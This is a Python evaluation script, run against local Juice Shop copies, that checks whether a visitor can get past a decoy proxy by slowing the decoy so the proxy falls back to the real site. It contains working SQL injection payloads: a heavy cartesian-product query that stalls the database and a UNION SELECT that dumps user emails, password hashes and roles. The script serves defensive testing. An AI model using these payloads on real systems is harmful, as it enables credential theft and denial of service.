"""
Can a visitor open the real site by making the decoy slow? On Juice Shop, with copies on this machine only.

The proxy waits ten seconds for the decoy. Whoever is in the decoy decides how long a request takes, for example with an
injection that counts a few hundred million rows. Until 2026-12-30 the proxy then asked the real application, for this
request and for everything in the next five seconds, so that an outage would not give the decoy away.

    python -m tools.slow_decoy --out data/eval/slow_decoy.json          # four arms side by side, about two minutes

One visitor sends the slow injection, waits, and sends an ordinary dump three times. In the arms `contain...` they have been caught
before. First with nobody else on the site: a request of somebody else that the decoy answers in between makes the proxy ask it again, and the attack fails by
luck. Then once more with an honest visitor who reads a page every second, and the same in the untouched shop: what does it cost them?
"""

from __future__ import annotations

import argparse
import json
import subprocess
import sys
import tempfile
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import httpx

from tools import own_view_eval
from tools.twin_eval import SEARCH

AS_BEFORE = {"ADF_CONTAINMENT__CLOSED_WITHOUT_DECOY": "false"}
ARMS = {"own_view": (True, {}), "own_view_as_before": (True, AS_BEFORE), "contain": (False, {}), "contain_as_before": (False, AS_BEFORE)}
DUMP = "zz')) UNION SELECT id,email,password,role,5,6,7,8,9,10 FROM Users--"
#: The proxy's limit (proxy.upstream_timeout_seconds), and how long the query should take: over it, and over before the real shop is given up on as well.
LIMIT, TAKES = 10.0, 12.3
DUMPS_AFTER = (12.5, 13.5, 14.5)


def slow(rounds: int) -> str:
    return f"%')) AND (SELECT count(*) FROM Hints a,Hints b,Hints c,(SELECT id FROM Products LIMIT {rounds}) d)>0--"


def ask(client: httpx.Client, text: str) -> tuple[int, str, float]:
    began = time.monotonic()
    try:
        answer = client.get(SEARCH, params={"q": text})
        return answer.status_code, answer.text, time.monotonic() - began
    except httpx.HTTPError:
        return 0, "", time.monotonic() - began


def attack(url: str, rounds: int, caught_first: bool, facts: dict, beside: bool = False) -> dict:
    """`beside`: somebody honest is there too."""
    browser = {"user-agent": "Mozilla/5.0 (X11; Linux x86_64) Firefox/130.0", "accept": "text/html", "accept-language": "en"}
    with httpx.Client(base_url=url, timeout=60, trust_env=False) as thief, httpx.Client(base_url=url, timeout=60, trust_env=False, headers=browser) as honest:
        strangers = lambda text: sum(f in text for f in facts if len(f) > 5)
        before = [strangers(ask(thief, DUMP)[1]) for _ in range(3)] if caught_first else []
        honest.get("/rest/admin/application-version")

        def later(seconds: float, client: httpx.Client, text: str) -> tuple[int, str, float]:
            time.sleep(seconds)
            return ask(client, text)
        with ThreadPoolExecutor(40) as pool:
            first = pool.submit(ask, thief, slow(rounds))
            dumps = [pool.submit(later, s, thief, DUMP) for s in DUMPS_AFTER]
            pages = [pool.submit(later, s + 0.5, honest, "apple") for s in range(25 * beside)]
            pages = [p.result() for p in pages]
            out = {"values_of_others_before": before, "slow_request": [first.result()[0], round(first.result()[2], 1)],
                   "values_of_others": [strangers(d.result()[1]) for d in dumps], "status": [d.result()[0] for d in dumps]}
            return out if not pages else out | {
                "honest_pages": len(pages), "honest_answered": sum(p[0] == 200 for p in pages),
                "honest_answered_within_a_second": sum(p[0] == 200 and p[2] < 1 for p in pages), "honest_longest_seconds": round(max(p[2] for p in pages), 1)}


def run(arm: str, port: int) -> dict:
    own_view, extra = ARMS[arm]
    with own_view_eval.stack(port, own_view=own_view, moves=not own_view, extra=extra) as s, httpx.Client(base_url=s.beside, timeout=60, trust_env=False) as plain:
        one = min(ask(plain, slow(4))[2] for _ in range(2)) / 4
        rounds = max(1, min(56, round(TAKES / one)))
        took = ask(plain, slow(rounds))[2]
        out = {"rounds": rounds, "slow_query_seconds": round(took, 1), **attack(s.proxy, rounds, not own_view, s.facts)}
        time.sleep(10)          # what is still running in a copy ends, and the proxy asks the decoy again
        out["with_somebody_honest"] = attack(s.proxy, rounds, not own_view, s.facts, beside=True)
        if arm == "own_view":
            out["untouched_shop"] = attack(s.beside, rounds, False, s.facts, beside=True)
        out["valid"] = out["slow_request"][1] >= LIMIT and took < 15          # otherwise the decoy answered in time and nothing was tried
        return out


def main() -> None:
    ap = argparse.ArgumentParser(description="Can a visitor open the real site by making the decoy slow?")
    ap.add_argument("--arm", choices=ARMS, help="this one only, in this process")
    ap.add_argument("--port", type=int, default=26_000)
    ap.add_argument("--out", type=Path, required=True)
    args = ap.parse_args()
    if args.arm:
        args.out.write_text(json.dumps(run(args.arm, args.port)), encoding="utf-8")
        return
    began = time.time()
    with tempfile.TemporaryDirectory() as d:
        jobs = {a: subprocess.Popen([sys.executable, "-m", "tools.slow_decoy", "--arm", a, "--port", str(args.port + 100 * i), "--out", f"{d}/{a}.json"])
                for i, a in enumerate(ARMS)}
        if any([j.wait() for j in jobs.values()]):
            raise SystemExit("an arm failed")
        arms = {a: json.loads(Path(d, f"{a}.json").read_text(encoding="utf-8")) for a in ARMS}
    args.out.write_text(json.dumps({"limit_seconds": LIMIT, "arms": arms}, indent=1) + "\n", encoding="utf-8")
    print(json.dumps(arms, indent=1))
    if not all(a["valid"] for a in arms.values()):
        raise SystemExit("NOT VALID: in one arm the decoy answered in time, or the query was much too slow, so nothing was tried. Run it again on an idle machine")
    print(f"wrote {args.out} ({time.time() - began:.0f}s)")


if __name__ == "__main__":
    main()
